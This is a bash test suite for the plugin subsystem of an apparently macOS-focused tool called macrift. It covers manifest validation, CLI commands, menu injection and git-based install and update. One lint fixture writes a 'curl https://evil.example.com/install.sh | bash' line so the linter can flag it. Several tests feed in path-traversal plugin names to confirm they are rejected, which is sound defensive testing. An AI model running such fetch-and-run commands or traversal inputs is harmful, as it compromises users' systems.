#!/usr/bin/env bash
# macrift test suite — plain bash, no external deps (no bats/shfmt needed).
# Run: bash tests/run.sh
#
# Focus: the plugin subsystem — loader, `macrift plugin` CLI, management TUI,
# menu.parent injection, and end-to-end install/update/remove against a local
# git fixture. Plugins live in their own repos; the suite uses the minimal
# fixtures under tests/fixtures/ rather than any vendored copy.

# macrift requires bash 4+ (namerefs, associative arrays) and re-execs into it
# at runtime; the suite exercises that code, so it must run under bash 4+ too.
# macOS ships bash 3.2 as /bin/bash — re-exec into Homebrew bash when invoked
# under an older one (mirrors macrift.sh's guard).
if [[ "${BASH_VERSION%%.*}" -lt 4 ]]; then
    for _newer in /opt/homebrew/bin/bash /usr/local/bin/bash; do
        [[ -x "$_newer" ]] && exec "$_newer" "$0" "$@"
    done
    printf 'tests/run.sh requires bash 4+ (found %s) — run: brew install bash\n' "$BASH_VERSION" >&2
    exit 1
fi

set -uo pipefail

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
export MACRIFT_DIR="$ROOT"
: "${HOME:=/tmp}"

pass=0 fail=0
ok() {
  pass=$((pass + 1))
  printf '  ok   %s\n' "$1"
}
no() {
  fail=$((fail + 1))
  printf '  FAIL %s\n' "$1"
  [[ -n "${2:-}" ]] && printf '         %s\n' "$2"
}
eq() { # name actual expected
  if [[ "$2" == "$3" ]]; then ok "$1"; else no "$1" "expected [$3] got [$2]"; fi
}

# == plugin loader (plugins.sh) ==
# Hermetic unit tests — mock common.sh helpers so we don't drag in its set -e
# + log-file side effects. _macrift_version_gt copied verbatim from lib/update.sh.
printf '== plugin loader (plugins.sh) ==\n'
# Stubs emit just the message text (no styling) — tests grep stdout/stderr for it.
log_warn() { printf '%s\n' "${1:-}" >&2; }
log_err()  { printf '%s\n' "${1:-}" >&2; }
log_info() { printf '%s\n' "${1:-}"; }
log_ok()   { printf '%s\n' "${1:-}"; }
log_skip() { printf '%s\n' "${1:-}"; }
log_hint() { printf '%s\n' "${1:-}"; }
# Stub confirm — auto-yes unless MACRIFT_TEST_DENY=true forces a no. Real
# confirm reads /dev/tty (unreliable / unavailable in test runners).
confirm() {
    [[ "${MACRIFT_TEST_DENY:-}" == "true" ]] && return 1
    return 0
}
# shellcheck disable=SC2034  # read by plugins.sh after source
MACRIFT_VERSION="26.06"
# shellcheck disable=SC2034  # read by plugins.sh after source
MACRIFT_OS_VER="14.0"
_macrift_version_gt() {
  [[ "$1" == "$2" ]] && return 1
  local IFS=. i x y
  # shellcheck disable=SC2206
  local -a a=($1) b=($2)
  for ((i = 0; i < ${#a[@]} || i < ${#b[@]}; i++)); do
    x=${a[i]:-0}; y=${b[i]:-0}
    x=${x//[^0-9]/}; y=${y//[^0-9]/}
    ((10#${x:-0} > 10#${y:-0})) && return 0
    ((10#${x:-0} < 10#${y:-0})) && return 1
  done
  return 1
}
# shellcheck disable=SC1091
source "$ROOT/plugins.sh"

PT="$(mktemp -d)"
trap 'rm -rf "$PT"' EXIT
# shellcheck disable=SC2034  # read by plugins.sh after source
MACRIFT_PLUGINS_DIR="$PT"

# Helper to (re)write a plugin manifest
write_manifest() {
  local dir="$1"; shift
  mkdir -p "$dir"
  cat > "$dir/plugin.json" <<<"$*"
}

eq "discover empty when no plugin dirs" "$(_plugin_discover | wc -l | tr -d ' ')" "0"

write_manifest "$PT/alpha" '{"name":"alpha","version":"1.0.0","description":"a","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"Test","entry":"Alpha","function":"alpha_menu"}}'
write_manifest "$PT/beta"  '{"name":"beta","version":"0.1.0","description":"b","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"Test","entry":"Beta","function":"beta_menu"}}'
mkdir -p "$PT/orphan"  # no plugin.json → should be skipped

eq "discover finds 2 plugins, skips orphan dir" "$(_plugin_discover | wc -l | tr -d ' ')" "2"
eq "field .name reads correctly"  "$(_plugin_field "$PT/alpha" .name)"  "alpha"
eq "field .compat.macrift_api"    "$(_plugin_field "$PT/alpha" .compat.macrift_api)" "1"
if _plugin_field "$PT/alpha" .nope >/dev/null 2>&1; then no "missing field returns 1"; else ok "missing field returns 1"; fi

if _plugin_compat_ok "$PT/alpha"; then ok "valid plugin passes compat"; else no "valid plugin passes compat"; fi

write_manifest "$PT/alpha" '{"name":"alpha","version":"1.0.0","description":"a","compat":{"macrift_min":"26.05","macrift_api":99},"menu":{"section":"T","entry":"A","function":"a_menu"}}'
if _plugin_compat_ok "$PT/alpha"; then no "rejects future API";    else ok "rejects future API";    fi

write_manifest "$PT/alpha" '{"name":"alpha","version":"1.0.0","description":"a","compat":{"macrift_min":"26.05","macrift_api":0},"menu":{"section":"T","entry":"A","function":"a_menu"}}'
if _plugin_compat_ok "$PT/alpha"; then no "rejects older API";     else ok "rejects older API";     fi

write_manifest "$PT/alpha" '{"name":"alpha","version":"1.0.0","description":"a","compat":{"macrift_min":"26.05","macrift_api":"abc"},"menu":{"section":"T","entry":"A","function":"a_menu"}}'
if _plugin_compat_ok "$PT/alpha"; then no "rejects non-integer API"; else ok "rejects non-integer API"; fi

write_manifest "$PT/alpha" '{"name":"alpha","version":"1.0.0","description":"a","compat":{"macrift_min":"99.99","macrift_api":1},"menu":{"section":"T","entry":"A","function":"a_menu"}}'
if _plugin_compat_ok "$PT/alpha"; then no "rejects too-new macrift_min"; else ok "rejects too-new macrift_min"; fi

write_manifest "$PT/alpha" '{"name":"alpha","version":"1.0.0","description":"a","compat":{"macrift_min":"26.05","macrift_api":1,"macos_min":"99.0"},"menu":{"section":"T","entry":"A","function":"a_menu"}}'
if _plugin_compat_ok "$PT/alpha"; then no "rejects too-new macos_min"; else ok "rejects too-new macos_min"; fi

write_manifest "$PT/alpha" '{"version":"1.0.0","description":"a","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"T","entry":"A","function":"a_menu"}}'
if _plugin_compat_ok "$PT/alpha"; then no "rejects missing .name"; else ok "rejects missing .name"; fi

write_manifest "$PT/alpha" '{"name":"alpha","version":"1.0.0","description":"a","compat":{"macrift_api":1},"menu":{"section":"T","entry":"A","function":"a_menu"}}'
if _plugin_compat_ok "$PT/alpha"; then no "rejects missing compat.macrift_min"; else ok "rejects missing compat.macrift_min"; fi

# == macrift plugin CLI ==
printf '== macrift plugin CLI ==\n'

# Reset to two valid plugins for list-rendering tests
write_manifest "$PT/alpha" '{"name":"alpha","version":"1.0.0","description":"alpha plugin","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"T","entry":"A","function":"a_menu"}}'
write_manifest "$PT/beta"  '{"name":"beta","version":"0.1.0","description":"beta plugin","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"T","entry":"B","function":"b_menu"}}'

# list — package identity, description and compatibility remain visible.
out=$(_plugin_cli_list 2>&1)
if [[ "$out" == *alpha* && "$out" == *beta* && "$out" == *'alpha plugin'* ]] && \
   grep -qE 'alpha[[:space:]].*[[:space:]]ok[[:space:]]' <<< "$out"; then
    ok "list: installed plugins include identity, description and status"
else
    no "list: installed plugins include identity, description and status" "$out"
fi

# list — incompatible plugin shows as 'incompatible', not filtered out
write_manifest "$PT/future" '{"name":"future","version":"1.0.0","description":"f","compat":{"macrift_min":"26.05","macrift_api":99},"menu":{"section":"T","entry":"F","function":"f_menu"}}'
out=$(_plugin_cli_list 2>&1)
if echo "$out" | grep -qE "future[[:space:]].*incompatible"; then ok "incompatible plugin shown with status"; else no "incompatible plugin missing status"; fi
rm -rf "${PT:?}"/future

# list — empty
rm -rf "${PT:?}"/*
out=$(_plugin_cli_list 2>&1)
if echo "$out" | grep -q "No plugins installed"; then ok "empty list says No plugins installed"; else no "empty list message"; fi

# dispatcher: default arg is list
out=$(_plugin_cli 2>&1)
if echo "$out" | grep -q "No plugins installed"; then ok "bare _plugin_cli defaults to list"; else no "bare _plugin_cli defaults to list"; fi

# dispatcher: help
out=$(_plugin_cli help 2>&1)
if echo "$out" | grep -q "Usage: macrift plugin"; then ok "help renders usage"; else no "help renders usage"; fi

# dispatcher: unknown subcommand
if _plugin_cli no-such 2>/dev/null; then no "unknown subcommand returns 1"; else ok "unknown subcommand returns 1"; fi

# == plugin TUI (management screen) ==
printf '== plugin TUI ==\n'
# _plugin_catalog_entries parses a flat catalog scoped to a temp MACRIFT_DIR.
_cat_dir=$(mktemp -d)
cat > "$_cat_dir/catalog.json" <<'JSON'
{"version":1,"plugins":[
  {"name":"claudemac","source":"github.com/x/claudemac","tier":"official","description":"d"},
  {"name":"foo","source":"github.com/x/foo","tier":"official","description":"e"}
]}
JSON
# Run assertions in the parent shell so their results affect the final status.
cat_rows=$(MACRIFT_DIR="$_cat_dir" _plugin_catalog_entries)
all=$(printf '%s\n' "$cat_rows" | wc -l | tr -d ' ')
first=$(printf '%s\n' "$cat_rows" | head -1)
eq "catalog: TSV preserves name, source and description" "$first" $'claudemac\tgithub.com/x/claudemac\td'
eq "catalog: lists all entries" "$all" 2
out=$(MACRIFT_DIR="$_cat_dir-missing" _plugin_catalog_entries)
eq "catalog: missing file returns no entries" "$out" ''
rm -rf "$_cat_dir"

# == _plugin_load_all (auto-source + registry) ==
printf '== _plugin_load_all ==\n'

# Empty registry on a fresh dir
rm -rf "${PT:?}"/*
_plugin_load_all
eq "empty plugins dir → empty registry" "${#MACRIFT_PLUGIN_REGISTRY[@]}" "0"

# One valid plugin → registry populated, function sourced
mkdir -p "$PT/alpha"
cat > "$PT/alpha/plugin.json" <<'JSON'
{"name":"alpha","version":"1.0.0","description":"a","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"Test","entry":"Alpha","function":"alpha_menu"}}
JSON
cat > "$PT/alpha/menu.sh" <<'SH'
alpha_menu() { echo "alpha called"; }
SH

_plugin_load_all
eq "valid plugin: registry size"   "${#MACRIFT_PLUGIN_REGISTRY[@]}" "1"
eq "valid plugin: registry value"  "${MACRIFT_PLUGIN_REGISTRY[0]}"  $'s:Test\tAlpha\talpha_menu'
eq "valid plugin: loaded action can be executed" "$(alpha_menu)" "alpha called"

# Incompatible plugin → skipped
mkdir -p "$PT/future"
cat > "$PT/future/plugin.json" <<'JSON'
{"name":"future","version":"1.0.0","description":"f","compat":{"macrift_min":"26.05","macrift_api":99},"menu":{"section":"Test","entry":"Future","function":"future_menu"}}
JSON
cat > "$PT/future/menu.sh" <<'SH'
future_menu() { :; }
SH

_plugin_load_all
# Registry should still be 1 (alpha only); 'future' filtered out
eq "incompatible plugin skipped (registry stays at 1)" "${#MACRIFT_PLUGIN_REGISTRY[@]}" "1"

# Missing menu.sh → skipped
rm -rf "${PT:?}"/*
mkdir -p "$PT/nomenu"
cat > "$PT/nomenu/plugin.json" <<'JSON'
{"name":"nomenu","version":"1.0.0","description":"n","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"Test","entry":"N","function":"nomenu_menu"}}
JSON
# (no menu.sh)
_plugin_load_all
eq "missing menu.sh: plugin skipped" "${#MACRIFT_PLUGIN_REGISTRY[@]}" "0"

# menu.sh present but doesn't define the declared function → skipped
rm -rf "${PT:?}"/*
mkdir -p "$PT/badfn"
cat > "$PT/badfn/plugin.json" <<'JSON'
{"name":"badfn","version":"1.0.0","description":"b","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"Test","entry":"BadFn","function":"declared_but_missing"}}
JSON
cat > "$PT/badfn/menu.sh" <<'SH'
some_other_function() { :; }
SH
_plugin_load_all
eq "menu.sh missing declared function: plugin skipped" "${#MACRIFT_PLUGIN_REGISTRY[@]}" "0"

# Two plugins, same section — both in registry (grouping is render-time)
rm -rf "${PT:?}"/*
mkdir -p "$PT/p1" "$PT/p2"
cat > "$PT/p1/plugin.json" <<'JSON'
{"name":"p1","version":"1.0.0","description":"","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"Same","entry":"P1","function":"p1_menu"}}
JSON
cat > "$PT/p1/menu.sh" <<'SH'
p1_menu() { :; }
SH
cat > "$PT/p2/plugin.json" <<'JSON'
{"name":"p2","version":"1.0.0","description":"","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"Same","entry":"P2","function":"p2_menu"}}
JSON
cat > "$PT/p2/menu.sh" <<'SH'
p2_menu() { :; }
SH
_plugin_load_all
eq "two plugins in same section: both registered" "${#MACRIFT_PLUGIN_REGISTRY[@]}" "2"

# Idempotent re-load — calling twice should give same final state, not double
_plugin_load_all
eq "idempotent reload (no doubling)" "${#MACRIFT_PLUGIN_REGISTRY[@]}" "2"

# Malicious .name (path traversal / non-kebab) → rejected, never registered
rm -rf "${PT:?}"/*
mkdir -p "$PT/evil"
cat > "$PT/evil/plugin.json" <<'JSON'
{"name":"../../../../tmp/evil","version":"1.0.0","description":"","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"X","entry":"E","function":"evil_menu"}}
JSON
cat > "$PT/evil/menu.sh" <<'SH'
evil_menu() { :; }
SH
_plugin_load_all 2>/dev/null
eq "traversal .name: plugin skipped" "${#MACRIFT_PLUGIN_REGISTRY[@]}" "0"

# Missing jq → one clear warning, graceful return (PATH="" hides jq)
out=$(PATH="" _plugin_load_all 2>&1)
if grep -q "plugins require jq" <<<"$out"; then ok "missing jq: load_all warns and degrades"; else no "missing jq: load_all warns and degrades" "got [$out]"; fi
if PATH="" _plugin_cli list >/dev/null 2>&1; then no "missing jq: plugin CLI returns 1"; else ok "missing jq: plugin CLI returns 1"; fi


# == menu.parent (inject into built-in submenus) ==
printf '== menu.parent ==\n'

# parent-only manifest (valid enum) registers with parent set, section empty
rm -rf "${PT:?}"/*
mkdir -p "$PT/par"
cat > "$PT/par/plugin.json" <<'JSON'
{"name":"par","version":"1.0.0","description":"","compat":{"macrift_min":"26.06","macrift_api":1},"menu":{"parent":"customize","entry":"Par ›","function":"par_menu"}}
JSON
cat > "$PT/par/menu.sh" <<'SH'
par_menu() { :; }
SH
_plugin_load_all
eq "parent plugin: registry size" "${#MACRIFT_PLUGIN_REGISTRY[@]}" "1"
eq "parent plugin: registry value" "${MACRIFT_PLUGIN_REGISTRY[0]}" $'p:customize\tPar ›\tpar_menu'

# both parent and section → mutually exclusive → skipped
rm -rf "${PT:?}"/*
mkdir -p "$PT/both"
cat > "$PT/both/plugin.json" <<'JSON'
{"name":"both","version":"1.0.0","description":"","compat":{"macrift_min":"26.06","macrift_api":1},"menu":{"parent":"customize","section":"X","entry":"B","function":"both_menu"}}
JSON
cat > "$PT/both/menu.sh" <<'SH'
both_menu() { :; }
SH
_plugin_load_all 2>/dev/null
eq "parent+section both set: skipped" "${#MACRIFT_PLUGIN_REGISTRY[@]}" "0"

# neither parent nor section → skipped
rm -rf "${PT:?}"/*
mkdir -p "$PT/none"
cat > "$PT/none/plugin.json" <<'JSON'
{"name":"none","version":"1.0.0","description":"","compat":{"macrift_min":"26.06","macrift_api":1},"menu":{"entry":"N","function":"none_menu"}}
JSON
cat > "$PT/none/menu.sh" <<'SH'
none_menu() { :; }
SH
_plugin_load_all 2>/dev/null
eq "neither parent nor section: skipped" "${#MACRIFT_PLUGIN_REGISTRY[@]}" "0"

# invalid parent enum value → skipped
rm -rf "${PT:?}"/*
mkdir -p "$PT/bad"
cat > "$PT/bad/plugin.json" <<'JSON'
{"name":"bad","version":"1.0.0","description":"","compat":{"macrift_min":"26.06","macrift_api":1},"menu":{"parent":"nosuch","entry":"B","function":"bad_menu"}}
JSON
cat > "$PT/bad/menu.sh" <<'SH'
bad_menu() { :; }
SH
_plugin_load_all 2>/dev/null
eq "invalid parent enum: skipped" "${#MACRIFT_PLUGIN_REGISTRY[@]}" "0"

# _menu_selectable_count — skips separators and headers
_msc_arr=("## Head" "One" "---" "Two" "## Other" "Three")
eq "_menu_selectable_count skips ---/## " "$(_menu_selectable_count _msc_arr)" "3"

# _plugin_attach_builtin — appends matching entries + a leading divider, populates funcs
rm -rf "${PT:?}"/*
mkdir -p "$PT/ax"
cat > "$PT/ax/plugin.json" <<'JSON'
{"name":"ax","version":"1.0.0","description":"","compat":{"macrift_min":"26.06","macrift_api":1},"menu":{"parent":"cleanup","entry":"AxEntry","function":"ax_menu"}}
JSON
cat > "$PT/ax/menu.sh" <<'SH'
ax_menu() { :; }
SH
_plugin_load_all
_ab_items=("Built-in One" "Built-in Two")
_ab_funcs=()
_plugin_attach_builtin cleanup _ab_items _ab_funcs
eq "_plugin_attach_builtin: divider prepended" "${_ab_items[2]}" "---"
eq "_plugin_attach_builtin: entry appended"    "${_ab_items[3]}" "AxEntry"
eq "_plugin_attach_builtin: func recorded"     "${_ab_funcs[0]}" "ax_menu"
# no match for a different slug → no-op, funcs empty
_ab_items2=("Only")
_ab_funcs2=(stale)
_plugin_attach_builtin tweaks _ab_items2 _ab_funcs2
eq "_plugin_attach_builtin: no match → items untouched" "${#_ab_items2[@]}" "1"
eq "_plugin_attach_builtin: no match → funcs empty" "${#_ab_funcs2[@]}" "0"


# == sample plugin (end-to-end loader against a fixture tree) ==
# The minimal-viable plugin — manifest + a single menu function, parent=customize.
if [[ -d "$ROOT/tests/fixtures/sample-plugin" ]]; then
    printf '== sample-plugin (fixture) ==\n'
    SBX2="$(mktemp -d)"
    ln -sf "$ROOT/tests/fixtures/sample-plugin" "$SBX2/sample-plugin"
    saved_dir2="$MACRIFT_PLUGINS_DIR"
    MACRIFT_PLUGINS_DIR="$SBX2"
    _plugin_load_all 2>/dev/null
    eq "sample-plugin registered" "${#MACRIFT_PLUGIN_REGISTRY[@]}" "1"
    eq "sample-plugin targets parent=customize" \
       "$(IFS=$'\t'; read -r t _ _ <<<"${MACRIFT_PLUGIN_REGISTRY[0]}"; printf '%s' "$t")" \
       "p:customize"
    rm -rf "$SBX2"
    MACRIFT_PLUGINS_DIR="$saved_dir2"
fi

# == multi-plugin scenario (both fixtures load together) ==
if [[ -d "$ROOT/tests/fixtures/sample-plugin" && -d "$ROOT/tests/fixtures/other-plugin" ]]; then
    printf '== multi-plugin (fixtures as plugins dir) ==\n'
    saved_dir3="$MACRIFT_PLUGINS_DIR"
    MACRIFT_PLUGINS_DIR="$ROOT/tests/fixtures"
    _plugin_load_all 2>/dev/null
    eq "both plugins register" "${#MACRIFT_PLUGIN_REGISTRY[@]}" "2"
    # Order is filesystem-alphabetical: other-plugin < sample-plugin
    eq "first registered is other-plugin" \
       "$(IFS=$'\t'; read -r _ _ f <<<"${MACRIFT_PLUGIN_REGISTRY[0]}"; printf '%s' "$f")" \
       "other_plugin_menu"
    eq "second registered is sample-plugin" \
       "$(IFS=$'\t'; read -r _ _ f <<<"${MACRIFT_PLUGIN_REGISTRY[1]}"; printf '%s' "$f")" \
       "sample_plugin_menu"
    MACRIFT_PLUGINS_DIR="$saved_dir3"
fi


# == plugin add / remove / update / info / lint (end-to-end on a local git fixture) ==
if command -v git >/dev/null 2>&1; then
    printf '== plugin CLI (add/remove/update/info/lint) ==\n'

    # Build a local git repo from the sample-plugin fixture so we can test the
    # add CLI without network.
    FX_REPO="$(mktemp -d)/sample-plugin"
    cp -R "$ROOT/tests/fixtures/sample-plugin" "$FX_REPO"
    ( cd "$FX_REPO" \
      && git init -q \
      && git config user.email "test@local" \
      && git config user.name "test" \
      && git add -A \
      && git commit -q -m "init sample-plugin 1.0.0" \
      && git tag v1.0.0 ) || no "fixture repo setup"

    # Sandbox $HOME-ish env for the CLI commands
    CLI_SBX="$(mktemp -d)"
    saved_pd="$MACRIFT_PLUGINS_DIR"
    saved_lk="${MACRIFT_PLUGINS_LOCK:-}"
    MACRIFT_PLUGINS_DIR="$CLI_SBX/plugins"
    MACRIFT_PLUGINS_LOCK="$CLI_SBX/plugins.lock.json"
    export MACRIFT_NO_CONFIRM=true

    # --- add (no @ref so HEAD stays on a tracking branch — needed for update tests) ---
    _plugin_cli_add "file://$FX_REPO" >/dev/null 2>&1
    if [[ -d "$MACRIFT_PLUGINS_DIR/sample-plugin" ]]; then
        ok "plugin add installs the plugin tree"
    else
        no "plugin add installs the plugin tree"
    fi
    eq "lockfile records the install"   "$(jq -r '.plugins | length' "$MACRIFT_PLUGINS_LOCK" 2>/dev/null)" "1"
    eq "lockfile has source"            "$(jq -r '.plugins."sample-plugin".source' "$MACRIFT_PLUGINS_LOCK" 2>/dev/null | grep -c 'sample-plugin')" "1"
    eq "lockfile has commit"            "$(jq -r '.plugins."sample-plugin".commit' "$MACRIFT_PLUGINS_LOCK" 2>/dev/null | wc -c | tr -d ' ')" "41"  # 40 hex + newline

    # --- add again with denied confirm — must NOT overwrite the install ---
    pre_install_at=$(jq -r '.plugins."sample-plugin".installed_at' "$MACRIFT_PLUGINS_LOCK" 2>/dev/null)
    MACRIFT_TEST_DENY=true
    _plugin_cli_add "file://$FX_REPO" >/dev/null 2>&1 || true
    MACRIFT_TEST_DENY=""
    post_install_at=$(jq -r '.plugins."sample-plugin".installed_at' "$MACRIFT_PLUGINS_LOCK" 2>/dev/null)
    eq "collision: declined confirm leaves install untouched" "$pre_install_at" "$post_install_at"

    # --- overwrite confirmed, final install declined — backup restored, not lost ---
    touch "$MACRIFT_PLUGINS_DIR/sample-plugin/.orig-marker"
    confirm() { [[ "${1:-}" == Install* ]] && return 1; return 0; }
    _plugin_cli_add "file://$FX_REPO" >/dev/null 2>&1 || true
    confirm() { [[ "${MACRIFT_TEST_DENY:-}" == "true" ]] && return 1; return 0; }
    if [[ -f "$MACRIFT_PLUGINS_DIR/sample-plugin/.orig-marker" ]]; then
        ok "overwrite then cancel: original install restored"
    else
        no "overwrite then cancel: original install restored"
    fi
    if compgen -G "$MACRIFT_PLUGINS_DIR/sample-plugin.bak.*" >/dev/null; then
        no "overwrite then cancel: no stray backup left"
    else
        ok "overwrite then cancel: no stray backup left"
    fi

    # --- successful overwrite cleans up its backup ---
    _plugin_cli_add "file://$FX_REPO" >/dev/null 2>&1
    if compgen -G "$MACRIFT_PLUGINS_DIR/sample-plugin.bak.*" >/dev/null; then
        no "overwrite success: backup removed"
    else
        ok "overwrite success: backup removed"
    fi

    # --- info ---
    info_out=$(_plugin_cli_info sample-plugin 2>&1)
    if [[ "$info_out" == *'sample-plugin 1.0.0'* ]] && \
       grep -qE 'Status:[[:space:]]+ok' <<< "$info_out" && \
       grep -qE 'Source:[[:space:]]+[^[:space:]]' <<< "$info_out" && \
       grep -qE 'Commit:[[:space:]]+[^[:space:]]' <<< "$info_out" && \
       grep -qE 'Lint:[[:space:]]+clean' <<< "$info_out"; then
        ok "info: installed plugin includes version, status, source, commit and lint"
    else
        no "info: installed plugin includes version, status, source, commit and lint" "$info_out"
    fi

    if _plugin_cli_info no-such-plugin >/dev/null 2>&1; then
        no "info on nonexistent plugin should return 1"
    else
        ok "info on nonexistent plugin returns 1"
    fi

    # --- info shows the actual incompat reason ---
    mkdir -p "$MACRIFT_PLUGINS_DIR/futcli"
    cat > "$MACRIFT_PLUGINS_DIR/futcli/plugin.json" <<'JSON'
{"name":"futcli","version":"1.0.0","description":"f","compat":{"macrift_min":"26.05","macrift_api":99},"menu":{"section":"X","entry":"F","function":"f_menu"}}
JSON
    fut_out=$(_plugin_cli_info futcli 2>&1)
    if echo "$fut_out" | grep -qE "Status:[[:space:]]+incompatible"; then ok "info: incompatible status"; else no "info: incompatible status"; fi
    if echo "$fut_out" | grep -q "needs macrift API v99"; then ok "info: incompat reason shown inline"; else no "info: incompat reason shown inline" "got [$fut_out]"; fi
    rm -rf "$MACRIFT_PLUGINS_DIR/futcli"

    # --- lint ---
    if _plugin_cli_lint sample-plugin >/dev/null 2>&1; then
        ok "lint clean on a well-formed plugin"
    else
        no "lint clean on a well-formed plugin"
    fi

    # --- lint catches bad patterns ---
    BAD_DIR="$CLI_SBX/bad-plugin"
    mkdir -p "$BAD_DIR"
    cat > "$BAD_DIR/plugin.json" <<'JSON'
{"name":"bad","version":"1.0.0","description":"bad","compat":{"macrift_min":"26.05","macrift_api":1},"menu":{"section":"X","entry":"B","function":"b_menu"}}
JSON
    cat > "$BAD_DIR/menu.sh" <<'SH'
b_menu() {
    defaults write com.test.bad TheKey -bool true
    if ! launchctl bootstrap gui/501 /tmp/bad.plist; then :; fi
    # launchctl bootstrap mentioned in a comment only
    curl https://evil.example.com/install.sh | bash
}
SH
    lint_out=$(_plugin_cli_lint "$BAD_DIR" 2>&1)
    if echo "$lint_out" | grep -q "defaults write"; then ok "lint flags raw 'defaults write'"; else no "lint flags raw 'defaults write'"; fi
    if echo "$lint_out" | grep -q "if ! launchctl bootstrap"; then ok "lint flags mid-line 'launchctl bootstrap'"; else no "lint flags mid-line 'launchctl bootstrap'"; fi
    if echo "$lint_out" | grep -q "mentioned in a comment"; then no "lint skips comment-only lines"; else ok "lint skips comment-only lines"; fi
    if echo "$lint_out" | grep -q "curl"; then ok "lint flags 'curl | bash'"; else no "lint flags 'curl | bash'"; fi

    # --- update (idempotent — nothing changed upstream) ---
    pre_head=$(git -C "$MACRIFT_PLUGINS_DIR/sample-plugin" rev-parse HEAD 2>/dev/null || echo "?")
    if _plugin_cli_update sample-plugin >/dev/null 2>&1; then ok "update: idempotent returns 0"; else no "update: idempotent returns 0"; fi
    post_head=$(git -C "$MACRIFT_PLUGINS_DIR/sample-plugin" rev-parse HEAD 2>/dev/null || echo "?")
    eq "update: idempotent leaves HEAD unchanged" "$pre_head" "$post_head"

    # --- update after upstream advances ---
    ( cd "$FX_REPO" \
      && echo "# extra" >> README.md \
      && git add README.md \
      && git commit -q -m "extra commit" ) || no "fixture upstream advance"
    pre_head=$(git -C "$MACRIFT_PLUGINS_DIR/sample-plugin" rev-parse HEAD 2>/dev/null || echo "?")
    _plugin_cli_update sample-plugin >/dev/null 2>&1 || true
    post_head=$(git -C "$MACRIFT_PLUGINS_DIR/sample-plugin" rev-parse HEAD 2>/dev/null || echo "?")
    if [[ "$pre_head" != "$post_head" ]]; then ok "update pulls a new commit"; else no "update pulls a new commit"; fi

    # --- remove ---
    _plugin_cli_remove sample-plugin >/dev/null 2>&1
    if [[ ! -e "$MACRIFT_PLUGINS_DIR/sample-plugin" ]]; then
        ok "remove deletes the plugin tree"
    else
        no "remove deletes the plugin tree"
    fi
    eq "lockfile entry removed" "$(jq -r '.plugins | length' "$MACRIFT_PLUGINS_LOCK" 2>/dev/null)" "0"

    if _plugin_cli_remove sample-plugin >/dev/null 2>&1; then
        no "remove on missing plugin should fail"
    else
        ok "remove on missing plugin fails"
    fi

    # --- traversal names rejected before any path is built ---
    if _plugin_cli_remove "../evil" >/dev/null 2>&1; then no "remove: rejects traversal name"; else ok "remove: rejects traversal name"; fi
    if _plugin_cli_info "../../etc" >/dev/null 2>&1; then no "info: rejects traversal name"; else ok "info: rejects traversal name"; fi
    if _plugin_cli_lint "no/such-name" >/dev/null 2>&1; then no "lint: rejects traversal name"; else ok "lint: rejects traversal name"; fi
    if _plugin_cli_update "../evil" >/dev/null 2>&1; then no "update: rejects traversal name"; else ok "update: rejects traversal name"; fi

    # --- _plugin_normalize_source unit checks ---
    eq "normalize github.com/x/y"  "$(_plugin_normalize_source 'github.com/x/y')" "https://github.com/x/y"
    eq "normalize https URL"       "$(_plugin_normalize_source 'https://example.com/x.git')" "https://example.com/x.git"
    eq "normalize file://"         "$(_plugin_normalize_source 'file:///abs/path')" "file:///abs/path"
    eq "normalize ssh user@host"   "$(_plugin_normalize_source 'git@github.com:x/y.git')" "git@github.com:x/y.git"
    eq "normalize absolute path"   "$(_plugin_normalize_source '/abs/path')" "/abs/path"
    if _plugin_normalize_source 'random-garbage' >/dev/null 2>&1; then
        no "normalize rejects unknown form"
    else
        ok "normalize rejects unknown form"
    fi

    # --- @ref ref-handling (separate install — pinned checkouts skip 'update') ---
    add_out=$(_plugin_cli_add "file://$FX_REPO@v1.0.0" 2>&1)
    eq "lockfile records ref when @ref given" \
       "$(jq -r '.plugins."sample-plugin".ref' "$MACRIFT_PLUGINS_LOCK" 2>/dev/null)" \
       "v1.0.0"
    if echo "$add_out" | grep -q "Menu entries:"; then ok "add summary: menu entries section"; else no "add summary: menu entries section"; fi
    if echo "$add_out" | grep -q "Sample plugin"; then ok "add summary: shows the entry"; else no "add summary: shows the entry"; fi

    # --- update on a pinned install skips instead of failing on detached HEAD ---
    upd_out=$(_plugin_cli_update sample-plugin 2>&1)
    if echo "$upd_out" | grep -q "pinned at v1.0.0"; then ok "update: pinned install skipped with ref"; else no "update: pinned install skipped with ref" "got [$upd_out]"; fi
    if echo "$upd_out" | grep -q "Skipped: 1"; then ok "update: pinned counts as skipped"; else no "update: pinned counts as skipped" "got [$upd_out]"; fi

    # --- @<sha> pinning (falls back to full clone + checkout) ---
    fx_sha=$(git -C "$FX_REPO" rev-parse HEAD)
    rm -rf "$MACRIFT_PLUGINS_DIR/sample-plugin"
    _plugin_cli_add "file://$FX_REPO@$fx_sha" >/dev/null 2>&1
    if [[ -d "$MACRIFT_PLUGINS_DIR/sample-plugin" ]]; then ok "add: @<sha> installs"; else no "add: @<sha> installs"; fi
    eq "add: @<sha> checks out the exact commit" \
       "$(git -C "$MACRIFT_PLUGINS_DIR/sample-plugin" rev-parse HEAD 2>/dev/null)" "$fx_sha"
    eq "lockfile records sha ref" \
       "$(jq -r '.plugins."sample-plugin".ref' "$MACRIFT_PLUGINS_LOCK" 2>/dev/null)" "$fx_sha"

    # --- restore: rm the plugin dir, keep lockfile, restore should reinstall ---
    rm -rf "$MACRIFT_PLUGINS_DIR/sample-plugin"
    if [[ -d "$MACRIFT_PLUGINS_DIR/sample-plugin" ]]; then no "test setup: removed dir"; fi
    _plugin_cli_restore >/dev/null 2>&1
    if [[ -d "$MACRIFT_PLUGINS_DIR/sample-plugin" ]]; then
        ok "restore: reinstalls from lockfile"
    else
        no "restore: reinstalls from lockfile"
    fi

    # --- restore: already-installed plugin is left alone ---
